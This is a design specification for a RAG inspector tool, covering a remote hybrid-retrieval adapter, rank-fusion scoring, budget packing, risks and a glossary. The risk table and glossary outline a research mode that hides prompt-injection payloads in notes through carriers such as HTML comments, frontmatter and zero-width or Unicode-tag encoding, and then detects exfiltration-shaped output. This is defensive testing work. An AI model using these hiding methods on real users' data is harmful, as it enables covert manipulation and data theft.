| Integration | Vitest + Testcontainers (Chroma, Postgres+pgvector) + MSW/nock for Claude & embeddings | Pipeline end-to-end on server, error mapping, fail-soft; from M6 a fake remote pipeline and a fake chat server on loopback (§18.14, §19.7) |
| Component | Vitest + React Testing Library | Panels, slider, histogram, template editor, attribution rendering |
| E2E | Playwright against server with `FakeEmbeddingProvider` + recorded Claude responses | Golden diagnostic journeys from spec §5.3 |
| Non-functional | Vitest bench, axe-core, `pnpm audit`, manual security checklist | Budgets in §12.5, a11y §12.6, security §12.2 |
| Live smoke (manual / nightly, opt-in) | Real Claude + Voyage keys | Catches upstream API drift |

Determinism: all automated tests run with no network and no API keys, using fake embeddings and fixture responses. From M6 a remote pipeline is replaced by a deterministic fake and by responses recorded from a seeded vault, and a model server by a fake chat server.

---

## 15. Delivery mapping

| Evening | Scope (backlog epics) | Commit |
|---|---|---|
| 1 | EP-01 foundation, EP-02 server, EP-03 in-memory adapter, EP-06 prompt builder, EP-07 generation, EP-09 shell + basic panels | `feat: server scaffold, three-panel React UI, in-memory adapter` |
| 2 | EP-03 Chroma + Supabase, EP-05 normalisation/histogram/threshold/rejected, EP-06 token estimation | `feat: Chroma and Supabase adapters with threshold controls and score histogram` |
| 3 | EP-04 embeddings + cache, EP-03 file adapter, EP-08 attribution, EP-09 attribution rendering + template editor | `feat: file directory adapter with caching, chunk attribution, and prompt template editor` |
| 4 (optional) | EP-10 compare, history, export | `feat: comparison mode, session history and JSON export` |
| Ongoing | EP-11 quality/security/observability, EP-12 docs & distribution | — |
| M6 | EP-13 remote pipeline adapter, EP-14 hybrid and multi-stage retrieval views, EP-15 provider-neutral generation | `feat: remote pipeline adapter (JALINGO profile) with stage provenance and budget views`; `feat: provider-neutral generation with an OpenAI-compatible backend and local-only mode` |
| M7 (optional) | EP-16 research mode | `feat: research mode for injection planting and reporting on a seeded test corpus` |

Evenings 1–4 and the ongoing work (EP-01 to EP-12, milestones M1 to M5) shipped as release 0.1.0; see `CHANGELOG.md`. Within M6 the order is EP-13, then EP-14 and EP-15 in either order: both depend on EP-13 and neither depends on the other. M7 depends on EP-13 and EP-15 and can be dropped without affecting M6 (§20.6).

---

## 16. Risks

| Risk | Likelihood | Impact | Mitigation |
|---|---|---|---|
| Embedding model mismatch between query and store | High | Garbage retrieval that looks like a tool bug | Dimension check, provider id warnings, docs |
| Attribution perceived as ground truth | Medium | Wrong diagnosis | Confidence opacity, disclaimer, method shown |
| Chroma/Supabase client API changes | Medium | Adapter breaks | Pinned versions, contract tests with containers in CI |
| Upstream latency/rate limits during live demos | Medium | Poor demo | Timeouts, retries, fail-soft, export/import of recorded payloads for offline demo |
| Customer data leakage via logs/exports | Low | High | Redaction, content-free info logs, localhost binding |
| Token estimate inaccurate for non-English/code | High | Misjudged context usage | "≈" labelling, optional exact count endpoint |
| Relative fused score read as a similarity | High | Wrong diagnosis; meaningless cross-run comparisons | Label on every bar, raw values beside it, no threshold control, compare view shows ranks only (§18.6) |
| Client packer diverges from the remote packer | Medium | Budget preview shows a context the pipeline would not build | Rule declared by the API, per-run conformance check, "approximate" label, re-run is authoritative, recorded fixtures in CI |
| Remote inspection API changes shape | Medium | Adapter fails or misreports | Version pin at connect, zod validation of every response, cross-check warnings, recorded fixtures per API version |
| A remote pipeline token or provider key leaks through config, logs, errors or exports | Low | High: read access to a private index | Env-only credentials, start-up refusal of literals, scrubber over every output, canary tests, fixture scan in CI |
| Server-side request forgery, or a credential forwarded by a redirect | Low | High | One outbound policy: single-origin guard, fixed paths, redirects refused, no destination in any request field (§12.8.2) |
| Private content sent to a public endpoint, by default or through a mistyped base URL | Medium | High for a personal vault | Content egress rule for remote pipelines (§12.8.4); local-only mode with one definition (§12.8.3); endpoint classes shown in `/health` |
| Blind cross-site request triggers a run against a private index | Medium | Load on the remote machine; content sent to a model if generation is on | JSON content-type requirement and Origin check on every route (D-25) |
| Recorded fixtures contain personal notes | Low | High | Recording script accepts only paths in the seeded vault's manifest; CI scan; fixtures README states the rule |
| Large candidate text makes payloads and history heavy | Medium | History quota reached sooner | Response cap, 200-candidate bound, existing ~5 MB history guard |
| Tailnet, remote machine or local model server unavailable during use | Medium | Run fails | Timeouts, specific hints, fail-soft generation, import of recorded payloads for offline work |
| A local `llama-server` build differs on timings or endpoints | Medium | Low | Defensive reads, source labels, estimate fallback; a table of what was checked (§19.6) and a live check before release |
| Token figures from different tokenisers read as one number | Medium | Misjudged budget or context usage | Every figure carries its source; one source per question; no sums across sources (§19.3) |
| Small-model attribution mistaken for ground truth | Medium | Medium | Pass 2 off by default for non-Claude providers; explicit warning; pass 1 is evidence-backed |
| A slow local model trips timeouts and looks like a failure | High | Low | 600 s default deadline for the provider; streaming shows progress; cancellation on disconnect |
| Research mode plants into a real vault | Low | High | Sentinel-only writes, seeded-corpus declaration for remote targets, double gate, forced local-only, synthetic-secret validation (D-33) |
| The inspector becomes an exfiltration sink through rendered output | Low | High | Inert renderer tested to make zero requests in browser and server; no listener; beacons on a non-resolving `.test` name (D-35) |
| An exported CSV executes injected formulas in a spreadsheet | Medium | Medium | Formula prefixing; hostile text fenced and escaped; tested |

## 17. Glossary

- **Candidate** — any chunk returned by the store for a query (accepted or rejected).
- **Accepted chunk** — candidate with `score ≥ threshold`, within `topK`; or, for a budget-selecting pipeline, a candidate the packer packed. Injected into the prompt.
- **Rejected chunk** — candidate with `score < threshold`; or a candidate the packer dropped, with its reason. Shown, never injected.
- **Drift** — the client preview (threshold, budget or template) differs from the request that produced the displayed response.
- **Attribution** — best-effort mapping of a response sentence to an included chunk, with method and confidence.
- **Remote retrieval pipeline** — a retrieval system that embeds, ranks, fuses and packs on its own side and exposes the result through a read-only inspection API. Attached with the `remote-pipeline` adapter.
- **Profile** — the description of one remote inspection API: its paths, version, wire format and mapping to the inspector's types. `jalingo-v1` is the first.
- **Hybrid retrieval** — retrieval that combines a keyword search and a vector search over the same chunks.
- **Stage** — one step of a retrieval pipeline that produces or changes a ranking: keyword list, vector list, fusion, boost, pack.
- **Provenance** — what each stage did to one chunk: its rank and raw score in each candidate list, its fused score and boosts, and the packer's decision.
- **BM25** — Best Matching 25, a keyword relevance score. SQLite FTS5 returns it as a negative number where lower is better; the inspector shows it as returned.
- **Reciprocal rank fusion (RRF)** — combining ranked lists by summing 1 / (k + rank) for each list a chunk appears in. With k = 60 and two lists of 20, values lie between 0.0125 and 0.0328.
- **Link boost** — an amount added to a chunk's fused score because its note is linked to a note of a higher-ranked chunk.
- **Final fused score** — RRF plus boosts; the value the remote pipeline orders candidates by. Stored as `rawScore` with `rawMetric: "rank_fusion"`.
- **Relative fused score** — the final fused score rescaled by min–max within one run, so the best candidate is 1 and the last is 0. Not a similarity and not comparable between runs.
- **Budget** — the number of tokens the packer may fill with chunks. For a budget-selecting pipeline it is the deciding rule, in place of threshold and Top K.
- **Packed chunk** — a candidate the packer placed in the context within the budget. The accepted chunks of a budget-selecting pipeline.
- **Dropped chunk** — a candidate the packer left out, with a reason: over budget, duplicate, filtered or other. The rejected chunks of a budget-selecting pipeline.
- **Next in line** — the first candidate dropped for the budget, with the number of tokens by which it missed.
- **Re-pack** — packing the returned candidates again at another budget in the browser, as a preview. Exact when the inspector's packer reproduces the remote result for the run, otherwise labelled approximate.
- **Skipped generation** — a run that stops after retrieval and prompt construction, because the adapter turns generation off or the content egress rule does not allow the provider. Nothing is sent to a model.
- **Endpoint class** — `loopback`, `private` or `public`, decided from an endpoint's URL alone (§12.8.1).
- **Outbound request policy** — the one set of rules for calls to operator-configured addresses: configured origin only, no redirects, capped responses, HTTPS off loopback (§12.8.2).
- **Local-only mode** — a mode in which no query, chunk, prompt or response is sent to a public endpoint, whether for generation, embedding, a remote pipeline or a store (§12.8.3).
- **Content egress rule** — the rule that chunks from a remote pipeline go to a generation provider only when it is on a loopback or private address, unless the operator opts in (§12.8.4).
- **Trace id** — a run's `id`, sent under an operator-named header so that records on other systems can be joined with the payload (§12.8.5).
- **Generation provider** — a backend that produces the model response for an already-built prompt — Claude Messages or an OpenAI-compatible Chat Completions endpoint — behind a common interface.
- **Chat-template boundary** — the point at which a server turns the inspector's JSON messages into a token string using its own template; the inspector's fidelity guarantee stops here.
- **Token figure** — a token count together with its source (estimate, Claude count, provider tokeniser or remote pipeline) and whether it is exact.
- **Carrier** — in research mode, a way of placing a planted payload in a note: visible text, HTML comment, Obsidian `%%comment%%`, YAML frontmatter, or zero-width / Unicode-tag encoding.
- **Canary** — in research mode, a unique synthetic marker planted with a payload: content (which note reached the prompt), secret (what would have leaked) or beacon (a URL encoding the payload id).
- **Delivered** — in research mode, the observable fact that a planted canary's text is present in the prompt that was sent.
- **Exfiltration-shaped artefact** — model output that takes the shape of an exfiltration channel — a Markdown image, a link or bare URL, or text shaped like a tool call. Detected, never fetched or executed.
- **Outcome ladder** — the observe-only trial outcomes of research mode: not-retrieved, retrieved-not-packed, delivered-ignored, delivered-emitted-canary, emitted-sink.

---

## 18. Remote retrieval pipelines and hybrid retrieval

Sections 1–17 assume a **vector store**: the inspector embeds the query, the store returns one similarity score per chunk, and a threshold decides what is injected. Some systems run their own retrieval pipeline instead — several candidate lists, a fusion step, boosts, and a packer that fills a token budget — and only expose the result. This section adds one adapter kind, `remote-pipeline`, that attaches to such a pipeline through a read-only inspection API, and extends the payload and UI so that every stage is visible. The inspector **shows** the remote pipeline; it does not re-implement or re-rank it.

The first profile is **JALINGO** (`jalingo-v1`): SQLite FTS5 keyword top 20 + brute-force vector top 20 → reciprocal rank fusion (k = 60) → link-neighbour boost → pack to a token budget (default 600), served at `POST /inspect/v1/search` on a private Tailscale network with a bearer token.

Everything here is additive. The four existing adapters, their results, the threshold slider and the contract suite behave exactly as before (§18.11). The payload gains optional members and its version moves to `"2"` for every run, while version 1 files stay readable (§18.10).

Outbound calls, local-only mode, the content egress rule and the trace id are defined once for the whole system in §12.8; this section applies them to remote pipelines.

### 18.1 Context and runtime

```mermaid
sequenceDiagram
    autonumber
    participant UI as React UI
    participant API as Hono /query
    participant P as Pipeline
    participant A as RemotePipelineAdapter
    participant G as guardedFetch
    participant R as Remote pipeline (inspection API)
    participant PB as PromptBuilder

    UI->>API: POST /query {query, adapterId, budgetTokens?}
    API->>P: runInspection(req)
    P->>A: search(query, {budgetTokens, includeRejected:true}, {warn, reportPipeline})
    Note over A: no EmbeddingProvider — the remote side embeds the query
    A->>G: POST {base}/inspect/v1/search {query, budget, include_text:true}
    G->>R: one origin only · Authorization: Bearer · trace header · redirect: manual · body cap · timeout
    R-->>G: keyword[] · vector[] · fused[] · packed[] · dropped[] · chunks{} · tokens_used
    G-->>A: validated JSON (≤ maxResponseBytes)
    A->>A: map to RetrievedChunk[] with provenance (packed = accepted, dropped = rejected)
    A-->>P: RetrievedChunk[] and reportPipeline(RetrievalPipelineInfo)
    P->>PB: build(template, packed chunks in pack order, query)
    Note over P: generation only if the content egress rule allows it (§12.8.4)
    P-->>API: InspectionPayload (metadata.pipeline)
    API-->>UI: 200 JSON
    UI->>UI: budget slider re-packs client-side (§18.8)
```

| External system | Interaction | Direction | Notes |
|---|---|---|---|
| Remote retrieval pipeline (JALINGO indexer) | `GET /inspect/v1/health`, `POST /inspect/v1/search` | Outbound, read-only | Operator-configured URL on a private network; bearer token from the environment; the remote side embeds the query |

### 18.2 Configuration

```json
{
  "adapters": [
    {
      "id": "jalingo",
      "kind": "remote-pipeline",
      "options": {
        "url": "https://envy.example-tailnet.ts.net",
        "profile": "jalingo-v1",
        "tokenEnv": "JALINGO_INSPECT_TOKEN",
        "apiVersion": "1",
        "timeoutMs": 15000,
        "maxResponseBytes": 2097152,
        "generation": "private",
        "traceHeader": "x-jalingo-trace-id"
      }
    }
  ]
}
```

| Option | Default | Rule |
|---|---|---|
| `url` | required | Base URL of the inspection API. `https:` only, unless the host is loopback or listed in `insecureHttpHosts` (§12.8.2). No userinfo, query or fragment. A path prefix is allowed. |
| `profile` | required | Wire format and mapping. `jalingo-v1` ships; a profile is one file plus a registry entry. |
| `tokenEnv` | required | **Name** of the environment variable that holds the bearer token. The token itself is never accepted in the config file (D-21). |
| `apiVersion` | profile's | Major version the adapter is pinned to. `connect()` fails when the remote reports a different major. |
| `timeoutMs` | `timeouts.searchMs` | Per request; cannot exceed `timeouts.searchMs`. |
| `maxResponseBytes` | 2 MiB | Hard cap on the response body, 64 KiB – 8 MiB. |
| `generation` | `"private"` | Content egress rule (§12.8.4, D-24). `"private"`: packed chunks go to the generation provider only when its endpoint is loopback or private, so nothing is sent to Claude. `"skip"`: retrieval only. `"any"`: any configured provider, including a hosted one. |
| `traceHeader` | none | Header name that carries the run id on the search call (§12.8.5). Must match `x-[a-z0-9-]{1,48}`. |

An `embeddingProvider` on a `remote-pipeline` adapter is a configuration error: it would never be used.

`loadConfig` resolves `tokenEnv` against the environment and keeps the value in `config.adapterSecrets[adapterId]`, a map that is never serialised and is handed to the adapter factory as a dependency, so `AdapterConfig.options` — the object `/adapters` redacts and returns — never contains it. An unset variable is a startup warning (like a missing `ANTHROPIC_API_KEY`) and a `connect()` failure whose hint names the variable. Tokens shorter than 16 characters are refused: the scrubber (§12.4) only masks values of 8 characters or more, and a credential that cannot be masked must not be accepted.

### 18.3 Adapter behaviour

`core/adapters/remote-pipeline.ts` implements `VectorStoreAdapter`. A **profile** (`core/adapters/profiles/*.ts`) owns everything specific to one remote API:

```ts
interface RemotePipelineProfile {
  readonly id: string;                         // "jalingo-v1"
  readonly apiMajor: string;                   // "1"
  readonly paths: { health: string; search: string };   // constants, never built from input
  apiVersionOf(json: unknown): string | undefined;      // read before the schema, so a new major is named
  buildSearchBody(query: string, budgetTokens: number | undefined): unknown;
  parseHealth(json: unknown): RemoteHealth;             // zod; throws on mismatch
  parseSearch(json: unknown, warn: (message: string) => void): RemotePipelineResult;
                                                        // zod; neutral form below; throws on the "fail"
                                                        // checks, warns on unknown reasons and undecided chunks
}

interface RemoteHealth {
  apiVersion: string;                          // "1.1"
  indexVersion: string;
  stages: StageDescriptor[];
  fusion: { method: "rrf"; k?: number; boosts: string[] };
  pack: PackRule;
  budget: { unit: "tokens"; default: number; min: number; max: number };
  embeddingModel?: string;
  tokeniser?: string;
  corpus?: { kind: string; id: string };   // "seeded-test" for a research instance (§20.1)
}

interface RemotePipelineResult {
  apiVersion: string;
  indexVersion: string;
  query: string;
  budgetTokens: number;
  tokensUsed: number;
  stageCounts: Record<string, number>;         // candidates per stage list, as returned
  candidates: RemoteCandidate[];               // one per fused chunk, in fused order
}

interface RemoteCandidate {
  id: string;
  text: string;
  path: string;
  headingPath: string[];
  tags: string[];
  hash: string;
  tokens: number;
  hits: StageHit[];
  fusion: { base: number; boosts: { name: string; value: number }[]; final: number };
  pack: { decision: "packed"; order: number; runningTotal: number }
      | { decision: "dropped"; reason: PackDropReason; remoteReason: string };
}
```

- **`connect()`** parses options, requires the token, then calls `GET {url}{paths.health}` through `guardedFetch` (§12.8.2). It checks that the reported `api_version` has the pinned major, records `index_version`, and derives capabilities from the health document. Idempotent; a failed connect is retried on the next call by the registry, as today.
- **`search()`** validates `budgetTokens` against the capability range, posts `{ query, budget, include_text: true }`, validates the response with the profile's schema, cross-checks it (below), maps it to `RetrievedChunk[]` and reports a `RetrievalPipelineInfo` through `context.reportPipeline`. There is **no automatic retry**: the remote side may be a small CPU-bound machine, and a diagnostic tool should surface a failure rather than double the load.
- **`capabilities()`** returns `{ nativeMetric: "rank_fusion", supportsRejected: true, maxTopK: 50, queryEmbedding: "remote", selection: "budget", budget, stages }`.

Mapping for `jalingo-v1`:

| `RetrievedChunk` | From the response |
|---|---|
| `id` | `chunk_id` |
| `text` | `chunks[chunk_id].text` |
| `source` | `chunks[chunk_id].path` |
| `metadata` | `{ path, headingPath, tags, hash, tokens }` |
| `rawScore`, `rawMetric` | `fused[].final`, `"rank_fusion"` |
| `score` | min–max of `final` over the fused candidates (§18.6) |
| `rank` | 1-based position by `final` descending (the order of `fused[]`) |
| `rejected` | `true` when the chunk is in `dropped[]` |
| `provenance.hits` | `keyword[]` → `{ stage: "keyword", rank, rawScore: bm25 }`; `vector[]` → `{ stage: "vector", rank, rawScore: cosine }` |
| `provenance.fusion` | `{ method: "rrf", base: rrf, boosts: [{ name: "link", value: link_boost }], final, rank }` |
| `provenance.pack` | packed: `{ decision: "packed", order, tokens, runningTotal }`; dropped: `{ decision: "dropped", tokens, reason, remoteReason }` |

Cross-checks on every response. The first group fails the run with `RETRIEVAL_FAILED`, because the payload would be wrong; the second adds a warning, because the payload is still the remote side's own account and the discrepancy is itself the finding:

| Check | On failure |
|---|---|
| Response matches the profile schema | fail, naming up to three offending paths (paths only, never values) |
| `api_version` major equals the pin | fail |
| Chunk ids unique within `fused[]`; every `keyword[]`/`vector[]`/`packed[]`/`dropped[]` id is in `fused[]` | fail |
| Every fused chunk has text, path and a token count | fail, hint: the API must be called with `include_text` and return `chunks{}` |
| `query` echoed equals the query sent | warn |
| `fused[]` is sorted by `final` descending | warn; the adapter sorts |
| `final` = `rrf` + `link_boost` within 1e-9 | warn |
| A fused chunk is in neither `packed[]` nor `dropped[]` | warn; treated as dropped with reason `other` |
| `tokens_used` equals the last `running_total` and ≤ `budget_tokens` | warn |
| `index_version` equals the one seen at `connect()` | warn: "index changed since connect"; the new value is recorded |
| An unknown `dropped[].reason` | warn; mapped to `other`, original kept in `remoteReason` |

**Skipped generation.** The content egress rule (§12.8.4) decides whether a remote run generates. With the default `generation: "private"` and Claude as the provider, or with `generation: "skip"`, the pipeline runs retrieval and prompt construction and stops. No request is made to any model, `response.text` is empty, `response.skipped` gives the reason (`"provider_not_private"` or `"adapter_retrieval_only"`), `attributionStatus` is `"skipped"` and timings are 0. Panel 3 says which it was and how to change it. A private vault's chunks therefore leave the operator's network only when the operator sets `generation: "any"`. With a generation provider on a loopback or private address (§19), the same default lets the run generate locally.

**The prompt is the inspector's, not the remote assistant's.** Panel 2 shows the prompt the inspector builds from the packed chunks with its own template (§8). It is exactly what the inspector would send to the model (quality goal #1 is unchanged), but it is not the prompt the remote system's agent layer assembles. Panel 2 carries a one-line note to that effect for `remote-pipeline` runs.

### 18.4 No query embedding

`runInspection()` has no embedding stage to skip. Query embedding has always been a private step inside each adapter's `search()`, using an `EmbeddingProvider` injected by `createRuntime()` (the §5 diagram shows `A->>E`, not `P->>E`). So:

- `RemotePipelineAdapter`'s dependencies are `{ fetch?, token, clock? }` — there is no `embeddings` member, and `createRuntime()` does not call `embeddingsFor()` for this kind;
- no embedding provider, API key or cache is touched during a remote run, in test mode or otherwise;
- `capabilities().queryEmbedding` is `"remote"`, and the UI states "Query embedded by the remote pipeline" where other adapters show their provider id;
- the provider-mismatch warning of §9.1 does not apply. The remote side reports its own model id in the health document for display.

Embedding the query a second time would also be wrong on its own terms: it would use a different model from the index, and would send the query to a third-party API that the remote pipeline deliberately does not use.

### 18.5 Contract additions

All new members are optional. An adapter that sets none of them is a threshold-selecting vector store, exactly as in §6.1.

```ts
type AdapterKind = "in-memory" | "chroma" | "supabase" | "file-directory" | "remote-pipeline";

/** DistanceMetric is unchanged and remains the only input normaliseScore() accepts. */
type ScoreMetric = DistanceMetric | "rank_fusion";
type SelectionRule = "threshold" | "budget";

interface AdapterCapabilities {
  nativeMetric: ScoreMetric;
  supportsRejected: boolean;
  maxTopK: number;
  embeddingDimensions?: number;
  queryEmbedding?: "inspector" | "remote";     // absent = "inspector"
  selection?: SelectionRule;                   // absent = "threshold"
  budget?: { unit: "tokens"; default: number; min: number; max: number }; // each 1..32 000; a profile clamps a larger max and refuses a larger min or default at connect
  stages?: StageDescriptor[];                  // candidate lists the adapter reports
}

interface SearchOptions {
  topK: number;
  threshold: number;
  includeRejected: boolean;
  candidateMultiplier?: number;
  budgetTokens?: number;                       // used only when selection === "budget"
}

interface SearchContext {
  warn: (message: string) => void;
  signal?: AbortSignal;
  reportPipeline?: (info: RetrievalPipelineInfo) => void;   // same pattern as warn
  traceId?: string;                            // the run's id, sent as the adapter's trace header (§12.8.5)
}

interface VectorStoreAdapter {
  // … §6.1 members unchanged …
  readonly contentEgress?: "private" | "skip" | "any";   // the adapter's `generation` option (§12.8.4)
}

interface StageDescriptor {
  id: string;                                  // "keyword" | "vector" for jalingo-v1
  kind: "keyword" | "vector";
  label: string;                               // "Keyword (FTS5 BM25)"
  metric: "bm25" | "cosine_similarity";
  better: "higher" | "lower";                  // SQLite bm25(): lower (more negative) is better
  limit: number;                               // 20; 0: declared but not in use
}

interface StageHit { stage: string; rank: number; rawScore: number }

type PackDropReason = "budget" | "duplicate" | "filtered" | "other";
interface PackRule { strategy: "greedy_stop" | "greedy_skip"; overheadTokens: number }

interface ChunkProvenance {
  hits: StageHit[];                            // empty never: a fused chunk came from ≥ 1 list
  fusion: {
    method: "rrf";
    base: number;                              // rrf
    boosts: { name: string; value: number }[]; // [{ name: "link", value }]
    final: number;                             // equals RetrievedChunk.rawScore
    rank: number;                              // equals RetrievedChunk.rank
  };
  pack: {
    decision: "packed" | "dropped";
    tokens: number;                            // the remote tokeniser's count
    order?: number;                            // 1-based position in the packed context
    runningTotal?: number;                     // tokens used up to and including this chunk
    reason?: PackDropReason;                   // dropped only
    remoteReason?: string;                     // the remote side's own word
  };
}

interface RetrievedChunk {
  // … §6.1 fields unchanged …
  rawMetric: ScoreMetric;
  provenance?: ChunkProvenance;                // present on every chunk of a pipeline run
}

interface RetrievalPipelineInfo {
  profile: string;                             // "jalingo-v1"
  apiVersion: string;
  indexVersion: string;
  queryEmbedding: "remote";
  embeddingModel?: string;
  stages: (StageDescriptor & { returned: number })[];
  fusion: { method: "rrf"; k?: number; boosts: string[] };
  selection: "budget";
  budget: { unit: "tokens"; requested: number; used: number; min: number; max: number; tokeniser?: string };
  pack: PackRule;
  repack: "exact" | "approximate";             // §18.8 conformance check
  score: { kind: "rank_fusion"; normalisation: "min_max"; min: number; max: number };
  timingsMs?: Record<string, number>;          // remote stage timings, when reported
}

interface QueryRequest { /* … */ budgetTokens?: number }          // 1..LIMITS.budgetTokensMax (32 000)
interface ResolvedQueryRequest { /* … */ budgetTokens?: number }  // the budget the remote side echoed
type ChunkOrdering = "score" | "document" | "reverse_score" | "pipeline";   // pipeline = pack order

interface InspectionPayload {
  schemaVersion: "1" | "2";                    // written as "2" from M6; "1" is still read (§18.10)
  // …
}
interface InspectionMetadata { /* … */ nativeMetric: ScoreMetric; pipeline?: RetrievalPipelineInfo }
interface ResponsePayload { /* … */ skipped?: { reason: "adapter_retrieval_only" | "provider_not_private" } }
```

The remote base URL is deliberately **not** in `RetrievalPipelineInfo`: a tailnet host name describes private infrastructure and has no place in an export. `metadata.adapterName` is `Remote pipeline (jalingo-v1)`.

**Adapter invariants by selection rule.** The contract suite reads `capabilities().selection` and runs the matching set.

| # | `selection: "threshold"` (§6.1) | `selection: "budget"` |
|---|---|---|
| 1 | Sorted by `score` descending; `rank` is 1..n | **Holds unchanged.** Packed chunks need not be a prefix of the list. |
| 2 | `score ∈ [0, 1]`, finite | **Holds unchanged** (min–max, §18.6); `rawMetric === nativeMetric === "rank_fusion"` |
| 3 | `rejected === (score < threshold)` | **3′:** `rejected === (provenance.pack.decision === "dropped")`. `threshold` is not consulted: the same query at threshold 0 and 1 returns the same partition. |
| 4 | At most `topK` accepted | **4′:** Σ `provenance.pack.tokens` over accepted chunks ≤ the budget, and equals `pipeline.budget.used`. `topK` is not consulted. |
| 5 | `includeRejected: false` returns no rejected chunks | **Holds unchanged** |
| 6 | `id` unique within a result set | **Holds unchanged** (and enforced on the remote response) |
| 7 | Errors are `AdapterError` | **Holds unchanged**: no raw `TypeError: fetch failed`, `AbortError` or `ZodError` escapes |
| 8 | — | **New:** every chunk has `provenance`; `provenance.fusion.final === rawScore`; `provenance.fusion.rank === rank`; packed chunks have `order` 1..m and a non-decreasing `runningTotal` |

### 18.6 What the 0–1 score means for a fused ranking

A reciprocal-rank-fusion score is not a similarity. With k = 60 and two lists, every `rrf` value lies between 1/80 = 0.0125 (rank 20 in one list) and 2/61 ≈ 0.0328 (rank 1 in both); the whole candidate set differs in the second and third decimal place, and a link boost moves it further. None of §10.1's mappings apply, and `normaliseScore()` still throws if asked (D-02).

**Decision (D-19): for a pipeline run, `score` is the min–max of the final fused score within the candidate set of that run.**

```ts
// shared/normalise.ts
function normaliseFused(finals: readonly number[]): { scores: number[]; min: number; max: number };
// score_i = (final_i − min) / (max − min); max === min (including a single candidate) → every score is 1
// a non-finite final → score 0 + warning, and it is left out of min and max
```

Why this rule:

- it needs nothing from the remote side beyond the numbers already returned — no k, no list count, no bound on the boost — so it works for any profile;
- it is strictly order-preserving and keeps ties as ties, so invariant 1 holds and `rank` is the fused rank;
- it spreads the candidates over the whole bar and histogram, where the raw values would all sit in one bucket; chunks found by both lists and chunks found by one separate visibly;
- it is always in [0, 1] and finite, so invariant 2, the zod schema, the score bar and the histogram builder are reused unchanged.

What it costs, and what the UI does about it:

| Consequence | Handling |
|---|---|
| The score is **relative to this candidate set**: the top candidate is always 1.00 and the last always 0.00, however good or bad they are | The score bar is labelled **"Relative fused score"**; the card says "rank fusion — not a similarity" and always shows the raw `final`, `rrf` and each boost beside it |
| Scores are not comparable across queries, budgets with different candidate sets, or adapters | Compare view shows ranks and never a score difference when either side is `rank_fusion` (§18.9) |
| A threshold on it would be meaningless | There is no threshold control for `selection: "budget"`; the deciding rule is the budget |

Rejected alternatives: dividing by the theoretical maximum (2/(k+1)) needs k and the list count and is broken by any boost; a rank-only scale (1 − (rank − 1)/(n − 1)) throws away the gap between "in both lists" and "in one"; a sigmoid or other squashing of raw values implies a calibration that does not exist.

**Stage scores are shown raw.** BM25 from SQLite FTS5 is unbounded and negative, with more negative meaning a better match; it is displayed as returned, with its rank and the words "lower is better", and is never mapped to 0–1. Cosine from the vector list is displayed as returned; its small bar uses the existing `cosine_similarity` mapping, which is a real similarity. Only `final` feeds `score`.

### 18.7 Accept and reject when a budget decides

| | Threshold selection | Budget selection |
|---|---|---|
| Deciding rule | `score ≥ threshold`, at most `topK` | The remote packer, filling `budget` tokens |
| Accepted | above threshold, within topK | **packed** |
| Rejected | below threshold | **dropped**, with a reason: `budget` (did not fit), `duplicate`, `filtered`, `other` |
| Who decides | the inspector's shared partitioner | the remote side; the inspector reports it |
| Request parameter | `threshold`, `topK` | `budgetTokens` (absent = the remote default, echoed into `payload.request.budgetTokens`) |
| Injection order | `chunkOrdering` | `pipeline` (pack order) unless the request names another ordering |

`payload.request.threshold` and `topK` are still present (the type is unchanged) but are not applied; the UI does not show them for these runs.

### 18.8 Budget slider — client-side re-packing

This mirrors §10.3. The response contains every fused candidate with its token count, so moving the budget re-packs the existing candidate set without a network call.

```ts
// shared/pack.ts — pure, used by the fake server, the conformance check and the UI
function packToBudget(
  candidates: readonly RetrievedChunk[],       // must carry provenance
  budgetTokens: number,
  rule: PackRule,
): RetrievedChunk[];
```

- Candidates are walked in fused rank order. A chunk is packed when `runningTotal + tokens + rule.overheadTokens ≤ budget`. Otherwise it is dropped with reason `budget`; `greedy_skip` continues to the next candidate, `greedy_stop` drops everything after it.
- Chunks the remote side dropped for a reason other than `budget` stay dropped at every budget. The inspector cannot re-decide a duplicate or a filter.
- **Conformance check.** The remote packer is not the inspector's code, so the adapter re-packs at the executed budget on every run and compares ids, order and running totals with `packed[]`. A match sets `pipeline.repack: "exact"`. A mismatch sets `"approximate"`, adds a warning, and the slider's preview is labelled "approximate — the client packer does not reproduce the remote packer for this run". The executed partition shown at the executed budget is always the remote side's own.
- **Slider.** Native `<input type="range">`, step 50 tokens (arrows 50, Shift+arrow and PageUp/PageDown 200, Home/End to the ends). Range: `budget.min` to the smaller of `budget.max` and the total tokens of all re-packable candidates rounded up to a step — beyond that nothing can change. `aria-valuetext`: "Budget 600 tokens, 4 chunks packed, 561 tokens used".
- **Packing meter.** Next to the slider, a bar of the packed chunks' token counts against the budget, with the next dropped chunk outlined and its shortfall in words ("next in line needs 173 more tokens").
- The prompt preview and token breakdown are recomputed from the new packed set via `shared/prompt-builder`.
- **Token figures.** The slider and the meter use the remote pipeline's own count for each chunk and never re-count. The context gauge keeps its own source (§8.5, §19.3). When the budget plus `maxTokens` exceeds the model's context window the slider shows a caution; it is advisory, because the two figures come from different tokenisers unless the remote pipeline reports the same one.
- **Drift.** `detectDrift` gains the reason `budget`. When the client budget differs from `payload.request.budgetTokens`, the banner reads "Preview — not what the remote pipeline packed: budget 900 instead of 600. Re-run to pack remotely." Re-run sends `budgetTokens`; the response is then the remote side's own packing.
- **Limitation, shown in the UI:** a larger budget cannot reveal chunks outside the returned candidates. When every re-packable candidate is packed, the hint reads "Every candidate the pipeline returned is packed. The candidate lists are fixed by the remote pipeline (20 keyword + 20 vector)."

### 18.9 UI behaviour

| Element | Threshold selection (unchanged) | Budget selection |
|---|---|---|
| Query bar | Top K, Threshold | **Budget (tokens)** replaces both; a line of text says why |
| Panel 1 heading count | accepted chunks | packed chunks, and "561 / 600 tokens" |
| Control | Threshold slider | Budget slider + packing meter (§18.8) |
| Histogram | score distribution, threshold marker | distribution of relative fused scores, bars marked packed / mixed / dropped, **no marker**; caption "Relative fused score · rank fusion, not similarity" |
| Chunk card | score bar, raw score and metric | relative fused score bar; stage badges ("Keyword #3 · Vector #11", or "Vector only"); a provenance table: each stage's rank and raw score, `rrf + link boost = final`, tokens, pack position and running total |
| Collapsed section | "Below threshold (n)" | **"Dropped by the packer (n)"**, grouped by reason, in fused rank order; the first `budget` drop is marked "next in line" with its shortfall — the counterpart of "rejected just below threshold" |
| Stage table | — | every candidate × keyword rank, BM25, vector rank, cosine, RRF, boost, final, fused rank, tokens, decision; sortable; summary "20 keyword · 20 vector · 31 fused (9 in both) · 4 packed · 561 / 600 tokens" |
